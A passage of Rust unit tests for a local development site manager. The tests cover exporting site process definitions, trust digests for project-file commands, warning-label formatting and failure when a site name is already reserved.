        link_site(&state, "acme", &dir).await;
        let spec = |name: &str, command: &str| yerd_ipc::SiteProcessSpec {
            name: name.into(),
            command: command.into(),
            cwd: None,
            kind: yerd_core::site_process::ProcessKind::Daemon,
            mode: yerd_core::site_process::ProcessMode::OnRequest,
            readiness: None,
            stop_signal: yerd_core::site_process::StopSignal::Term,
            stop_grace_secs: None,
        };
        for process in [
            spec(
                yerd_core::laravel_rust::SERVER_PROCESS,
                "SERVER_HOST=127.0.0.1 SERVER_PORT=8100 npm run dev",
            ),
            spec("queue", "cargo run --bin worker"),
        ] {
            ok(handle_mutation(
                Request::AddSiteProcess {
                    site: "acme".into(),
                    process,
                },
                &state,
            )
            .await);
        }
        let (_, _, _, contents) = contents_of(export("acme", None, &state).await);
        assert!(!contents.contains("SERVER_PORT"), "{contents}");
        assert!(!contents.contains("laravel-rust"), "{contents}");
        assert!(!contents.contains("[[processes]]"), "{contents}");
    }

    #[tokio::test]
    async fn export_keeps_the_files_processes() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        std::fs::write(dir.join(PROJECT_FILE_NAME), WITH_PROCESSES).unwrap();
        let (commands, digest, trusted) = trust_of(export("acme", None, &state).await);
        assert_eq!(commands, vec!["npm run dev".to_owned()]);
        assert!(digest.is_some());
        assert!(!trusted);
        let written = ProjectFile::load(&dir.join(PROJECT_FILE_NAME))
            .unwrap()
            .unwrap();
        assert_eq!(written.idle_timeout, None);
        assert_eq!(written.processes.len(), 1);
    }

    #[test]
    fn labelled_lines_keep_the_status_prefix_first() {
        let warning = labelled(Some("acme"), WARNING_PREFIX, "text");
        assert_eq!(warning, "warning: acme: text");
        assert!(warning.starts_with(WARNING_PREFIX));
        let failed = labelled(Some("acme"), FAILED_PREFIX, "text");
        assert!(failed.starts_with(FAILED_PREFIX));
        assert_eq!(labelled(Some("acme"), "", "Applied: x"), "acme: Applied: x");
        assert_eq!(labelled(None, WARNING_PREFIX, "text"), "warning: text");
        assert_eq!(labelled(None, "", "text"), "text");
    }

    #[tokio::test]
    async fn a_busy_name_is_fatal_without_finishing_the_job() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some("name = \"acme\"\n"));
        let prepared = prepare(&dir, None, None, &state).await.ok().unwrap();
        assert!(reserve_all(&state, &["acme".to_owned()]).await);
        let (job_id, cancel_rx) = state.jobs.create().await;
        let dl: Arc<dyn Downloader> = Arc::new(UrlDl::default());
        let outcome = apply_in_job(&job_id, prepared, &state, &dl, &cancel_rx, Some("acme")).await;
        assert!(matches!(outcome, Outcome::Fatal(_)));
        let Response::JobProgress { state: job, .. } = state.jobs.poll(&job_id, 0).await else {
            panic!("expected JobProgress");
        };
        assert_eq!(job, JobState::Running);
    }
}
